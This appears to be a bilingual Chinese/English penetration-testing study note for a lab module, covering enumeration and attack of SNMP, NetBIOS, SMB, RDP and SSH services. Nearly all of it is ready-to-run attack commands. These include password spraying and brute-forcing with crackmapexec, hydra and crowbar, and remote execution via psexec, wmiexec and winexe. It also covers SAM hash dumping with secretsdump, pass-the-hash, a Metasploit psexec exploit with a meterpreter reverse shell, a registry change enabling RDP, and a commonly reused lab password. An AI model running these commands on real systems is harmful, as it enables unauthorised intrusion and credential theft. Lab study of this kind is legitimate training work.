Enumeration & Service
===

🔙 [MENU README](../README.md#note)

# iLab
Module 6 
```
Parrot Security       192.168.0.18    172.19.19.18
Windows Server 2019   192.168.0.20
Windows Server 2008   192.168.0.7, 21
SSH Server            192.168.0.70
WordPress             192.168.0.24
```
---

# SNMP
SNMP 是一種用於管理和監視網絡設備的協議，通常在路由器、交換機、伺服器等設備上使用，UDP161
SNMP is a protocol used for managing and monitoring network devices, typically used in routers, switches, servers, and other similar devices. UDP 161
```bash
sudo nmap 192.168.0.* --open -p161 -sU -oG - | grep Up | cut -d ' ' -f2 > snmp_list

sudo nmap 192.168.0.1 --open -p161 
# 觀察:
# 上面掃描的時候明明192.168.0.1有開snmp
# 怎麼單獨掃就沒有了呢
#Observation:
# SNMP was clearly enabled at 192.168.0.1 during the scan above.
# Why is it missing when scanned separately?

sudo nmap 192.168.0.1 --open -p161 -sU --reason
# 觀察:
# nmap若不加-sU會將Reason : no-response當作沒有開啟
Observation:
# nmap without -sU will treat Reason: no-response as not enabled.

# Scan ip_list
sudo nmap -sU -p161 --open -n -Pn -iL ip_list.txt -oG > snmp_list
```
snmp-check
```bash
# 檢查snmp配置和安全性的工具
#Tools for checking SNMP configuration and security
snmp-check 192.168.0.20

snmp-check 192.168.0.22
```
onesixtyone SNMP狀態確認器 SNMP Status Verifier
```bash
# onesixtyone 通常用於查找社群字串（community strings）或爆破 SNMP v1/v2 的密碼

# 嘗試使用 "public" 作為 Coummunty Strings 來訪問目標設備的 SNMP 服務，以收集有關設備的信息

# onesixtyone is typically used to find community strings or brute-force SNMP v1/v2 passwords

# Try using "public" as a Community String to access the target device's SNMP service to gather information about the device.
onesixtyone -i snmp_list public # 蒐集主機資訊 Collect console information
```
Nmap Script - SNMP Account
```bash
sudo nmap 192.168.0.20 -p161 -sU -n -Pn --script snmp-win32-users
```
---

# NetBIOS & NetBT
Introduction
```bash
# port
UDP 137 # 名稱解析 Name resolution
UDP 138 # 服務宣告 Service Announcement

一般來說網路架構的底層是Socket (IP:PORT)
Generally speaking, the underlying layer of network architecture is the Socket.


# NetBIOS 
微軟之前有一套自己的網路架構底層為NetBIOS
Microsoft previously had its own network architecture based on NetBIOS.
並透過NetBIOS Name來確定唯一性，16 Char(1-15:Name、16:ServiceID)
Uniqueness is determined through the NetBIOS Name, a 16-char set (1-15: Name, 16: ServiceID).
NetBIOS 是指 Network Basic Input/Output System，是一個作業系統級的API
NetBIOS stands for Network Basic Input/Output System, which is a system-level API.

# NetBT (NetBIOS over TCP/IP)
NetBT能讓舊有運用NetBIOS API的軟體，能夠在現代TCP/IP網路上繼續運作，即NetBIOS over TCP/IP
NetBT allows legacy software that uses the NetBIOS API to continue operating on modern TCP/IP networks, i.e., NetBIOS over TCP/IP.
NetBT 需要每台計算機有一個唯一的 NetBIOS 名稱，這通常就是該計算機的Computer Name
NetBT requires each computer to have a unique NetBIOS name, which is typically the computer's Computer Name.
不過這個架構在Win2000就已經結束
However, this architecture was discontinued in Windows 2000.
```
Detection Windows
```bash
# Cmd
nbtstat -n                # Local Computer Name
SERVER2019     <00>       # service.msc -> Workstation service
SERVER2019     <20>       # service.msc -> Server service
# <00> - 一般表示工作站服務名稱 Generally indicates the workstation service name.
# <03> - 一般表示信使服務名稱 Generally indicates the name of a messenger service.
# <20> - 一般表示文件服務名稱（Server service）Generally represents the file service name.
#         [NetBIOS name of the computer]
# <1B> - 一般表示主域控制器名稱（Domain master browser）Generally represents the primary domain controller name.
# <1C> - 一般表示域控制器組名 Generally represents the domain controller group name.
#        [NetBIOS domain name for the machine]
# <1E> - 一般表示瀏覽服務選舉名稱 Generally indicates the name of the browsing service election.
# <1D> - 一般表示本地主瀏覽器名稱（Local master browser）Generally refers to the local main browser name.
# <1F> - 一般表示 NetDDE 服務名稱 Generally represents the NetDDE service name.

nbtstat -a $ComputerName  # 指定host的NetBIOS資訊 NetBIOS information for the specified host
nbtstat -A $IP            # Remote Host的NetBIOS資訊 Host NetBIOS Information
ping $ComputerName
nbtstat -c                # Cache Record
```
Access Windows
```bash
# Windows
net view
net view /domain
net view /domain:workgroup
net view \\192.168.0.7
net view \\$ComputerName

net view \\$ComputerName /all
dir \\$ComputerName/c$

net use \\$ComputerName Pa$$w0rd /u:administrator
```
Detection Linux
```bash
# Scan
nbtscan 192.168.0.1-254
nbtscan 192.168.0.22 -v

# ComputerName > IP
nmblookup $ComputerName
# IP > ComputerName
nmblookup -A $IP
```
Access Linux
```bash
smbclient -N -L 192.168.0.22  #匿名登入並列舉 #Anonymous login and listing
smbclient -U 'Administrator%Pa$$w0rd' //192.168.0.22/c$
smbclient -U 'Administrator%Pa$$w0rd' //192.168.0.22/c$ -c 'dir'
```
---

# CIFS / SMB
Intorduction
```
TCP SMB - 445
1. Authentication
2. File & Print sharing(allow file access)
3. IPC (inter-process commuication) > RCE

SMB version
V1 : 
V2 : 加入Digital Signature，不再發生中間人攻擊 Adding Digital Signature eliminates man-in-the-middle attacks.
V3 : 加入Encryption，不怕被側錄封包 Adding Encryption prevents packets from being intercepted.
```
Detect
```bash
# port
TCP 139,445
# 差別在於139還是走NetBT 445是真的Socket The difference lies in whether 139 uses NetBT or 445 is a true socket.

nmap -iL -p445 -sVC
nmap --script smb-os-discovery,smb-protocols
nmap -n --script smb-os-discovery,smb-protocols $IP
nmap 192.168.0.* -p445 --open -n -Pn -oG - | grep Up | cut -d ' ' -f2 > ip_smb
nmap -iL smb_list.txt -n -Pn -p445 -sV --script smb-os-discovery,smb-protocols
```
Crack Password
```bash
# crackmapexec高效SMB爆破工具 crackmapexec is a high-efficiency SMB cracking tool.
# Install
python3 -m pip list | grep impacket # Impacket Version > 0.9.23
python3 -m pip install --upgrade impacket

# 密碼爆破 Brute force password cracking
crackmapexec smb ip_smb -u administrator -p $passwordlist | grep 'Pwn3d!'

# 密碼噴灑 Password spray
crackmapexec smb 192.168.0.7 -u userlist.txt -p $password --continue-on-success
```
Access
```bash
# psexec
psexec.py 'administrator:Pa$$w0rd'@192.168.0.22

# wmiexec
python3 wmiexec.py administrator:1234567@172.25.3.100

# winexe
winexe -U 'Username%Password' //<IP> cmd.exe
winexe -U 'administrator%Pa$$w0rd' //192.168.0.22 cmd.exe

# Hash Access
# Get User + SAM Hash
secretsdump.py 'administrator:Pa$$w0rd'@192.168.0.7
# pth-winexe 在2016後的機器成功率其實不高 The success rate of machines after 2016 is actually not high.
pth-winexe –U 'Username%<LM_hash:NTLM_hash>' //<IP> cmd.exe
psexec.py 'administrator'@192.168.0.22 -hashes :$hash

# Meta (msf)
msconsole -q
use exploit/windows/smb/psexec
options
set rhost 172.0.0.4
set smbuser administrator
set smbpass 12345
set payload windows/meterpreter/reverse_tcp
exploit
shell
search -f file.txt
```
---

# RDP
```bash
TCP 3389
```
Crack
```bash
# hydra
hydra rdp://192.168.0.7 -l administrator -p 'Pa$$w0rd'
hydra rdp://192.168.0.7 -L Username.txt -P Password.txt

# crowbar
sudo apt install -y crowbar 
git clone https://github.com/galkan/crowbar
apt-get install -y nmap openvpn freerdp-x11 vncviewer
# -v: 輸出詳細資訊 Output detailed information
crowbar [-v] -b rdp -s <IP/CIDR> -u user -c password
crowbar [-v] -b rdp -s <IP/CIDR> -U Users.txt -C Passwords.txt
crowbar -b rdp -s 192.168.0.7/32 -u administrator -C Passwords.txt

tail crowbar.log # 進度 因為crowbar預設再背景跑 Progress is being made because the crowbar is running in the background (preset).
```
xfreerdp
```bash
# Environment
sudo dpkg -l | grep freerdp
# 以下全部都要2.3version以上 All of the following require version 2.3 or higher.
freerdp2-x11
libfreerdp2-2
libfreerdp-client2-2

# update
sudo apt-key adv --keyserver keyserver.ubuntu.com --recv-keys 823BF07CEB5C469B

# Access
xfreerdp /size:90% /v:<rdp_IP> /u:<user> /p:<password>
xfreerdp /size:90% /v:192.168.0.7 /u:'administrator' /p:'Pa$$w0rd'

xfreerdp /size:90% /v:<rdp_IP> /u:<user> /pth:<ntlm_hash>
```
reg
```bash
# Windows遠桌開關 Windows Remote Desktop Switch

# 1為關  0為開 1 for off, 0 for on
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
```

---

# SSH
Metasploit
```bash
msfconsole -q

use auxiliary/scanner/ssh/ssh_enumusers
set rhosts <IP>
set user_file Wordlist/Username.txt
set check_false true
exploit
```
hydra
```bash
hydra -t 4 -l <username> -P <passwords.txt> ssh://<ssh_IP>
hydra -t 4 -L <users.txt> -P <passwords.txt> ssh://<ssh_IP>

hydra -t 4 -l aleksander -P Passwords.txt ssh://192.168.0.70  #dolphin
hydra -t 4 -l administrator -p 'Infinit3' ssh://192.168.0.70
```

---

# Windows Access
```bash
impacket-atexec CPNETCPNET.LOCALNET/cpent:Pa\$\$w0rd123@127.0.0.1 "certutil -hashfile C:\\Users\\Administrator\\flag.txt SHA256"

impacket-atexec administrator:1234567@172.25.30.4 "dir C:\\Users\\Administrator\\Documents\\"

python3 wmiexec.py administrator:1234567@172.25.30.55
```

---

# OWASPBWA 
```bash
# 如果看到題目的靶機是這個平臺的，很常用這組密碼，可以試試看
# If you see that the target machine in the challenge uses this platform, and this password is frequently used, you can try it.
# https://code.google.com/archive/p/owaspbwa/wikis/UserGuide.wiki
Pa$$w0rd123
```
